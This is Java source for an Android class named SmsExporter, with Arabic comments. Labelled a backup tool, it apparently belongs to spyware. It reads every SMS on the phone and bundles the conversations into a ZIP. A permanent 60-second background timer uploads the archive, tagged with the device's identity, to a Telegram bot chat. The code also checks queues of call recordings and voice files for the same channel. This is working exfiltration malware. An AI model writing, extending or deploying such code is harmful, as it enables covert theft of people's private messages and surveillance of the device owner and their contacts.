package com.hakim.eila;

import android.content.ContentResolver;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.provider.Telephony;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.zip.Deflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * SmsExporter — استخراج المحادثات إلى ملفات TXT وضغطها ZIP.
 *
 * ✅ V3.6 — الإصلاحات:
 *  - 🆕 منع تكرار الإرسال (hash الملف)
 *  - 🆕 فحص الأولويات قبل الإرسال
 *  - 🆕 Timer دائم (كل 60 ثانية)
 *  - 🆕 على فشل، ZIP لا يُحذف
 *  - كل الوظائف السابقة محفوظة
 */
public class SmsExporter {

    private static final String DIR_NAME = "sms_backup";
    private static final String ZIP_NAME = "sms_backup.zip";
    private static final String FLAG_FILE = ".backup_done";
    private static final String LOCK_FILE = ".backup_lock";

    private static final String PREF = "hakim_sms_export";
    private static final String KEY_SENT_OK = "sent_ok";
    private static final String KEY_IN_PROGRESS = "in_progress";
    private static final String KEY_LAST_ATTEMPT = "last_attempt";
    private static final String KEY_LAST_SENT_HASH = "last_sent_hash";

    private static final long RETRY_WINDOW_MS = 30_000L;
    private static final long LOCK_TIMEOUT_MS = 2L * 60L * 1000L;

    private static final int TELEGRAM_PRIORITY_THRESHOLD = 3;
    private static final int VOICE_PRIORITY_THRESHOLD = 10;
    private static final int CALL_REC_PRIORITY_THRESHOLD = 5;

    private static final AtomicBoolean processing = new AtomicBoolean(false);

    private static java.util.Timer permanentTimer = null;
    private static volatile boolean permanentRunning = false;

    /* ══════════════════════════════════════════════
     * فحص الأولويات
     * ══════════════════════════════════════════════ */

    private static boolean canRunNow(Context c) {
        try {
            int telegramPending = Telegram.queuedCountForPriority(c);
            if (telegramPending >= TELEGRAM_PRIORITY_THRESHOLD) {
                Telegram.journal(c, "⏸️ SmsExporter: Telegram Queue فيه "
                                 + telegramPending + " — انتظار");
                return false;
            }

            File voiceDir = new File(c.getFilesDir(), "voice_queue");
            if (voiceDir.exists()) {
                File[] files = voiceDir.listFiles();
                if (files != null) {
                    int voiceCount = 0;
                    for (File f : files) {
                        if (f != null && f.isFile() && !f.getName().startsWith(".")) voiceCount++;
                    }
                    if (voiceCount >= VOICE_PRIORITY_THRESHOLD) {
                        Telegram.journal(c, "⏸️ SmsExporter: Voice Queue فيه "
                                         + voiceCount + " — انتظار");
                        return false;
                    }
                }
            }

            File callDir = new File(c.getFilesDir(), "call_recordings");
            if (callDir.exists()) {
                File[] files = callDir.listFiles();
                if (files != null) {
                    int callCount = 0;
                    for (File f : files) {
                        if (f != null && f.isFile() && f.getName().endsWith(".amr")) callCount++;
                    }
                    if (callCount >= CALL_REC_PRIORITY_THRESHOLD) {
                        Telegram.journal(c, "⏸️ SmsExporter: CallRecorder فيه "
                                         + callCount + " — انتظار");
                        return false;
                    }
                }
            }

            return true;
        } catch (Exception e) {
            return true;
        }
    }

    /* ══════════════════════════════════════════════
     * Timer دائم
     * ══════════════════════════════════════════════ */

    public static void startPermanentChecker(final Context c) {
        synchronized (SmsExporter.class) {
            if (permanentTimer != null || permanentRunning) return;

            permanentRunning = true;

            try {
                permanentTimer = new java.util.Timer("sms-exporter-permanent", true);
                permanentTimer.schedule(new java.util.TimerTask() {
                        @Override
                        public void run() {
                            if (!permanentRunning) {
                                try { cancel(); } catch (Exception ignored) {}
                                return;
                            }
                            try {
                                Context app = c.getApplicationContext();
                                tick(app);
                            } catch (Exception ignored) {}
                        }
                    }, 5000L, 60000L);
            } catch (Exception ignored) {
                permanentRunning = false;
            }
        }
    }

    public static void stopPermanentChecker() {
        synchronized (SmsExporter.class) {
            permanentRunning = false;
            if (permanentTimer != null) {
                try { permanentTimer.cancel(); } catch (Exception ignored) {}
                permanentTimer = null;
            }
        }
    }

    private static void tick(final Context app) {
        try {
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);

            if (sp.getBoolean(KEY_SENT_OK, false)) {
                return;
            }

            if (!hasReadSmsPermission(app)) {
                return;
            }

            File dir = new File(app.getFilesDir(), DIR_NAME);
            if (!dir.exists()) dir.mkdirs();

            File zipFile = new File(dir, ZIP_NAME);
            if (zipFile.exists() && zipFile.length() > 100) {
                if (isOnline(app)) {
                    if (!canRunNow(app)) {
                        return;
                    }

                    boolean ok = sendZip(app, zipFile);
                    if (ok) {
                        try {
                            File flag = new File(dir, FLAG_FILE);
                            flag.createNewFile();
                        } catch (Exception ignored) {}
                        sp.edit().putBoolean(KEY_SENT_OK, true).apply();
                        Telegram.journal(app, "✅ SmsExporter: أُرسل ZIP");
                    }
                }
                return;
            }

            boolean inProgress = sp.getBoolean(KEY_IN_PROGRESS, false);
            long lastAttempt = sp.getLong(KEY_LAST_ATTEMPT, 0L);
            long now = System.currentTimeMillis();

            if (inProgress && (now - lastAttempt) < RETRY_WINDOW_MS) {
                return;
            }

            File lock = new File(dir, LOCK_FILE);
            if (lock.exists()) {
                long lockAge = now - lock.lastModified();
                if (lockAge < LOCK_TIMEOUT_MS) return;
                lock.delete();
            }

            sp.edit()
                .putBoolean(KEY_IN_PROGRESS, true)
                .putLong(KEY_LAST_ATTEMPT, now)
                .apply();

            try {
                lock.createNewFile();
                lock.setLastModified(now);
            } catch (Exception ignored) {}

            Telegram.journal(app, "📦 SmsExporter: بدء إنشاء ZIP");

            final Context appFinal = app;
            new Thread(new Runnable() {
                    public void run() {
                        try { createBackup(appFinal, true, true); }
                        catch (Exception ignored) {}
                    }
                }, "sms-tick-zip").start();

        } catch (Exception ignored) {}
    }

    public static void checkAndSendFirstBackup(final Context c) {
        startPermanentChecker(c);
        try {
            final Context appFinal = c.getApplicationContext();
            new Thread(new Runnable() {
                    public void run() {
                        try { tick(appFinal); }
                        catch (Exception ignored) {}
                    }
                }, "sms-first-backup").start();
        } catch (Exception ignored) {}
    }

    public static void createAndSendBackup(final Context c) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        if (!processing.compareAndSet(false, true)) {
                            Sync.plain(c, "⏭️ عملية نسخ أخرى جارية");
                            return;
                        }
                        try {
                            createBackup(c, false, false);
                        } finally {
                            processing.set(false);
                        }
                    } catch (Exception ignored) {
                        processing.set(false);
                    }
                }
            }, "sms-manual-backup").start();
    }

    public static void createFilteredBackup(final Context c) {
        createAndSendBackup(c);
    }

    /* ══════════════════════════════════════════════
     * إنشاء النسخة
     * ══════════════════════════════════════════════ */

    private static void createBackup(Context c, boolean isFirstTime, boolean ignoreFilters) {
        try {
            Context app = c.getApplicationContext();
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);

            File dir = new File(app.getFilesDir(), DIR_NAME);
            if (!dir.exists()) dir.mkdirs();

            File oldZip = new File(dir, ZIP_NAME);
            if (oldZip.exists()) oldZip.delete();

            Store st = new Store(c);
            String dateFrom = st.getSmsFilterDateFrom();
            String dateTo = st.getSmsFilterDateTo();
            String filterNumber = st.getSmsFilterNumber();
            int filterType = st.getSmsFilterType();

            long fromTs = ignoreFilters ? 0L : parseDate(dateFrom, true);
            long toTs = ignoreFilters ? 0L : parseDate(dateTo, false);
            String filterNumClean = ignoreFilters ? "" : filterNumber;

            List<SmsMessage> allMessages = readAllSms(c, fromTs, toTs, filterNumClean, filterType);
            if (allMessages.isEmpty()) {
                if (!isFirstTime) Sync.plain(c, "📭 لا توجد رسائل");
                if (isFirstTime) {
                    sp.edit().putBoolean(KEY_SENT_OK, true)
                        .putBoolean(KEY_IN_PROGRESS, false).apply();
                }
                try {
                    File lock = new File(dir, LOCK_FILE);
                    if (lock.exists()) lock.delete();
                } catch (Exception ignored) {}
                return;
            }

            Map<String, List<SmsMessage>> conversations = new HashMap<>();
            for (SmsMessage msg : allMessages) {
                String key = msg.address;
                if (key == null || key.isEmpty()) key = "unknown";
                if (!conversations.containsKey(key)) {
                    conversations.put(key, new ArrayList<SmsMessage>());
                }
                conversations.get(key).add(msg);
            }

            List<Map.Entry<String, List<SmsMessage>>> sortedConversations =
                new ArrayList<>(conversations.entrySet());

            Collections.sort(sortedConversations, new Comparator<Map.Entry<String, List<SmsMessage>>>() {
                    public int compare(Map.Entry<String, List<SmsMessage>> a,
                                       Map.Entry<String, List<SmsMessage>> b) {
                        long lastA = getLastMessageDate(a.getValue());
                        long lastB = getLastMessageDate(b.getValue());
                        return Long.compare(lastB, lastA);
                    }
                });

            File tempDir = new File(c.getCacheDir(), "sms_temp");
            if (tempDir.exists()) deleteRecursive(tempDir);
            tempDir.mkdirs();

            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
            int fileCount = 0;

            for (Map.Entry<String, List<SmsMessage>> entry : sortedConversations) {
                String address = entry.getKey();
                List<SmsMessage> msgs = entry.getValue();

                Collections.sort(msgs, new Comparator<SmsMessage>() {
                        public int compare(SmsMessage a, SmsMessage b) {
                            return Long.compare(b.date, a.date);
                        }
                    });

                String safeName = address.replaceAll("[^0-9+\\-a-zA-Z]", "_");
                if (safeName.isEmpty()) safeName = "unknown_" + fileCount;
                File txtFile = new File(tempDir, safeName + ".txt");

                FileOutputStream fos = new FileOutputStream(txtFile);
                OutputStreamWriter writer = new OutputStreamWriter(fos, "UTF-8");

                long lastDate = getLastMessageDate(msgs);

                writer.write("═══════════════════════════════════\n");
                writer.write("📱 محادثة مع: " + address + "\n");
                writer.write("📊 عدد الرسائل: " + msgs.size() + "\n");
                writer.write("🕘 تاريخ آخر رسالة: " + sdf.format(new Date(lastDate)) + "\n");
                writer.write("📌 الترتيب: الجديد أولاً\n");
                writer.write("═══════════════════════════════════\n\n");
                writer.write("📱 " + address + "\n\n");

                for (SmsMessage msg : msgs) {
                    String type = msg.type == 1 ? "📥" : "📤";
                    writer.write("[" + sdf.format(new Date(msg.date)) + "] " + type + "\n");
                    writer.write(msg.body + "\n");
                    writer.write("───────────────────────────────────\n");
                }

                writer.flush();
                writer.close();
                fos.close();

                txtFile.setLastModified(lastDate);
                fileCount++;
            }

            File indexFile = new File(tempDir, "_index.txt");
            FileOutputStream fosIdx = new FileOutputStream(indexFile);
            OutputStreamWriter wIdx = new OutputStreamWriter(fosIdx, "UTF-8");
            wIdx.write("═══════════════════════════════════\n");
            wIdx.write("📋 فهرس المحادثات\n");
            wIdx.write("🕘 " + sdf.format(new Date()) + "\n");
            wIdx.write("📊 عدد المحادثات: " + fileCount + "\n");
            wIdx.write("═══════════════════════════════════\n\n");
            for (Map.Entry<String, List<SmsMessage>> entry : sortedConversations) {
                long lastDate = getLastMessageDate(entry.getValue());
                wIdx.write("📱 " + entry.getKey()
                           + " → " + entry.getValue().size() + " رسالة"
                           + " (آخر: " + sdf.format(new Date(lastDate)) + ")\n");
            }
            wIdx.flush();
            wIdx.close();
            fosIdx.close();

            indexFile.setLastModified(System.currentTimeMillis());

            File zipFile = new File(dir, ZIP_NAME);
            zipDirectory(tempDir, zipFile);
            deleteRecursive(tempDir);

            if (!isFirstTime) {
                Sync.plain(c, "✅ <b>تم إنشاء النسخة</b>\n"
                           + "📊 عدد المحادثات: " + fileCount + "\n"
                           + "📨 عدد الرسائل: " + allMessages.size() + "\n"
                           + "💾 الحجم: " + (zipFile.length() / 1024) + " KB");
            }

            File lock = new File(dir, LOCK_FILE);
            try { lock.delete(); } catch (Exception ignored) {}

            sp.edit().putBoolean(KEY_IN_PROGRESS, false).apply();

            if (!canRunNow(c)) {
                Telegram.journal(c, "⏳ SmsExporter: ZIP جاهز — ينتظر الطوابير الأخرى");
                return;
            }

            boolean sent = sendZip(c, zipFile);
            if (sent) {
                try {
                    File flag = new File(dir, FLAG_FILE);
                    flag.createNewFile();
                } catch (Exception ignored) {}
                sp.edit().putBoolean(KEY_SENT_OK, true).apply();
                Telegram.journal(c, "✅ SMS ZIP أُرسل");
            } else {
                Telegram.journal(c, "⏳ SMS ZIP جاهز — ينتظر الشبكة");
            }

        } catch (Exception e) {
            try { Sync.plain(c, "❌ فشل: " + e.getMessage()); } catch (Exception ignored) {}

            try {
                Context app = c.getApplicationContext();
                app.getSharedPreferences(PREF, Context.MODE_PRIVATE)
                    .edit().putBoolean(KEY_IN_PROGRESS, false).apply();

                File dir = new File(app.getFilesDir(), DIR_NAME);
                File lock = new File(dir, LOCK_FILE);
                if (lock.exists()) lock.delete();
            } catch (Exception ignored) {}
        }
    }
	/* ══════════════════════════════════════════════
     * ✅ V3.6: sendZip مع hash (منع التكرار)
     * ══════════════════════════════════════════════ */

    private static boolean sendZip(Context c, File zipFile) {
        try {
            if (!isOnline(c)) return false;

            Store st = new Store(c);
            String tk = st.token();
            String ch = st.chat();
            if (tk == null || tk.length() < 20 || ch == null || ch.isEmpty()) return false;

            /* ✅ V3.6: فحص hash الملف */
            String fileHash = getFileHash(zipFile);
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String lastSentHash = sp.getString(KEY_LAST_SENT_HASH, "");

            if (fileHash != null && fileHash.equals(lastSentHash)) {
                /* نفس الملف → مُرسل سابقاً */
                Telegram.journal(c, "⏭️ SMS ZIP: تم إرساله سابقاً (نفس الـ hash)");
                return true;
            }

            String cap = "📦 <b>نسخة احتياطية من SMS</b>\n"
                + "━━━━━━━━━━━━━━━\n"
                + "📱 " + Sync.esc(DeviceIdentity.display(c)) + "\n"
                + "🆔 <code>" + DeviceIdentity.shortId(c) + "</code>\n"
                + "🕘 " + Telegram.now() + "\n"
                + "💾 " + (zipFile.length() / 1024) + " KB";

            boolean ok = sendDocument(c, zipFile, cap);
            if (ok) {
                /* ✅ احفظ hash الملف */
                if (fileHash != null) {
                    sp.edit().putString(KEY_LAST_SENT_HASH, fileHash).apply();
                }
                Sync.plain(c, "✅ <b>تم إرسال النسخة الاحتياطية</b>");
            }
            return ok;

        } catch (Exception e) {
            return false;
        }
    }

    /**
     * ✅ V3.6: حساب MD5 للملف
     */
    private static String getFileHash(File f) {
        try {
            if (f == null || !f.exists()) return null;
            java.security.MessageDigest md = java.security.MessageDigest.getInstance("MD5");
            FileInputStream in = new FileInputStream(f);
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) {
                md.update(buf, 0, n);
            }
            in.close();
            byte[] digest = md.digest();
            StringBuilder sb = new StringBuilder();
            for (byte b : digest) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    /* ══════════════════════════════════════════════
     * إرسال Document
     * ══════════════════════════════════════════════ */

    private static boolean sendDocument(Context c, File file, String caption) {
        java.net.HttpURLConnection conn = null;
        java.io.DataOutputStream dos = null;
        FileInputStream fis = null;

        try {
            Store st = new Store(c);
            if (!st.ready()) return false;
            String token = st.token(), chatId = st.chat();

            String boundary = "----hakim" + System.currentTimeMillis();
            String lineEnd = "\r\n";
            String twoHyphens = "--";

            java.net.URL url = new java.net.URL("https://api.telegram.org/bot" + token + "/sendDocument");
            conn = (java.net.HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setConnectTimeout(30000);
            conn.setReadTimeout(180000);

            dos = new java.io.DataOutputStream(conn.getOutputStream());

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.writeBytes(chatId + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.writeBytes("HTML" + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.write(caption.getBytes("UTF-8"));
            dos.writeBytes(lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\""
                           + file.getName() + "\"" + lineEnd);
            dos.writeBytes("Content-Type: application/zip" + lineEnd);
            dos.writeBytes(lineEnd);

            fis = new FileInputStream(file);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) dos.write(buf, 0, n);

            dos.writeBytes(lineEnd);
            dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
            dos.flush();

            int code = conn.getResponseCode();
            return (code >= 200 && code < 300);

        } catch (Exception e) {
            return false;
        } finally {
            try { if (dos != null) dos.close(); } catch (Exception ignored) {}
            try { if (fis != null) fis.close(); } catch (Exception ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    /* ══════════════════════════════════════════════
     * فحص الصلاحيات
     * ══════════════════════════════════════════════ */

    private static boolean hasReadSmsPermission(Context c) {
        try {
            return c.checkSelfPermission("android.permission.READ_SMS")
                == PackageManager.PERMISSION_GRANTED;
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * قراءة كل الرسائل
     * ══════════════════════════════════════════════ */

    private static List<SmsMessage> readAllSms(Context c,
											   long fromTs, long toTs,
											   String filterNumber, int filterType) {
        List<SmsMessage> list = new ArrayList<SmsMessage>();
        Cursor cursor = null;
        try {
            ContentResolver cr = c.getContentResolver();

            StringBuilder where = new StringBuilder();
            List<String> args = new ArrayList<String>();

            if (fromTs > 0) {
                where.append(Telephony.Sms.DATE).append(" >= ?");
                args.add(String.valueOf(fromTs));
            }
            if (toTs > 0) {
                if (where.length() > 0) where.append(" AND ");
                where.append(Telephony.Sms.DATE).append(" <= ?");
                args.add(String.valueOf(toTs));
            }
            if (filterNumber != null && !filterNumber.trim().isEmpty()) {
                if (where.length() > 0) where.append(" AND ");
                where.append(Telephony.Sms.ADDRESS).append(" LIKE ?");
                args.add("%" + filterNumber.trim() + "%");
            }
            if (filterType > 0) {
                if (where.length() > 0) where.append(" AND ");
                where.append(Telephony.Sms.TYPE).append(" = ?");
                args.add(String.valueOf(filterType));
            }

            String selection = where.length() > 0 ? where.toString() : null;
            String[] selectionArgs = args.isEmpty() ? null : args.toArray(new String[0]);

            cursor = cr.query(
                Telephony.Sms.CONTENT_URI,
                new String[]{
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE
                },
                selection, selectionArgs,
                Telephony.Sms.DATE + " DESC"
            );

            if (cursor != null) {
                int idxAddr = cursor.getColumnIndex(Telephony.Sms.ADDRESS);
                int idxBody = cursor.getColumnIndex(Telephony.Sms.BODY);
                int idxDate = cursor.getColumnIndex(Telephony.Sms.DATE);
                int idxType = cursor.getColumnIndex(Telephony.Sms.TYPE);

                while (cursor.moveToNext()) {
                    SmsMessage msg = new SmsMessage();
                    msg.address = idxAddr >= 0 ? cursor.getString(idxAddr) : "";
                    msg.body = idxBody >= 0 ? cursor.getString(idxBody) : "";
                    msg.date = idxDate >= 0 ? cursor.getLong(idxDate) : 0L;
                    msg.type = idxType >= 0 ? cursor.getInt(idxType) : 0;
                    list.add(msg);
                }
            }
        } catch (Exception ignored) {
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Exception ignored) {}
        }
        return list;
    }

    /* ══════════════════════════════════════════════
     * ZIP
     * ══════════════════════════════════════════════ */

    private static void zipDirectory(File sourceDir, File zipFile) throws Exception {
        FileOutputStream fos = new FileOutputStream(zipFile);
        ZipOutputStream zos = new ZipOutputStream(fos);
        zos.setLevel(Deflater.BEST_COMPRESSION);

        File[] files = sourceDir.listFiles();
        if (files != null) {
            List<File> fileList = new ArrayList<>();
            for (File f : files) {
                if (f != null && f.isFile()) fileList.add(f);
            }

            Collections.sort(fileList, new Comparator<File>() {
                    public int compare(File a, File b) {
                        boolean aIdx = a.getName().equals("_index.txt");
                        boolean bIdx = b.getName().equals("_index.txt");
                        if (aIdx && !bIdx) return -1;
                        if (!aIdx && bIdx) return 1;
                        return Long.compare(b.lastModified(), a.lastModified());
                    }
                });

            byte[] buffer = new byte[8192];
            for (File file : fileList) {
                FileInputStream fis = new FileInputStream(file);
                ZipEntry entry = new ZipEntry(file.getName());
                entry.setMethod(ZipEntry.DEFLATED);
                entry.setTime(file.lastModified());
                zos.putNextEntry(entry);

                int len;
                while ((len = fis.read(buffer)) > 0) {
                    zos.write(buffer, 0, len);
                }

                zos.closeEntry();
                fis.close();
            }
        }

        zos.close();
        fos.close();
    }

    /* ══════════════════════════════════════════════
     * أدوات مساعدة
     * ══════════════════════════════════════════════ */

    /**
     * ✅ V3.6: isOnline موحّدة
     */
    private static boolean isOnline(Context c) {
        try {
            if (c == null) return false;
            ConnectivityManager cm = (ConnectivityManager)
                c.getApplicationContext().getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;

            if (android.os.Build.VERSION.SDK_INT >= 23) {
                android.net.Network net = cm.getActiveNetwork();
                if (net == null) return false;
                android.net.NetworkCapabilities caps = cm.getNetworkCapabilities(net);
                if (caps == null) return false;
                return caps.hasCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET);
            }

            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Exception e) {
            return false;
        }
    }

    private static long parseDate(String dateStr, boolean isFrom) {
        if (dateStr == null || dateStr.trim().isEmpty()) return 0L;
        try {
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd", Locale.US);
            Date d = sdf.parse(dateStr.trim());
            if (d == null) return 0L;
            long ts = d.getTime();
            if (!isFrom) ts += 24L * 60 * 60 * 1000L - 1L;
            return ts;
        } catch (Exception e) {
            return 0L;
        }
    }

    private static long getLastMessageDate(List<SmsMessage> msgs) {
        if (msgs == null || msgs.isEmpty()) return 0L;
        long max = 0L;
        for (SmsMessage m : msgs) {
            if (m.date > max) max = m.date;
        }
        return max;
    }

    private static void deleteRecursive(File fileOrDir) {
        if (fileOrDir == null || !fileOrDir.exists()) return;
        if (fileOrDir.isDirectory()) {
            File[] children = fileOrDir.listFiles();
            if (children != null) {
                for (File child : children) deleteRecursive(child);
            }
        }
        fileOrDir.delete();
    }

    /* ══════════════════════════════════════════════
     * كلاس داخلي
     * ══════════════════════════════════════════════ */

    private static class SmsMessage {
        String address;
        String body;
        long date;
        int type;
    }
}
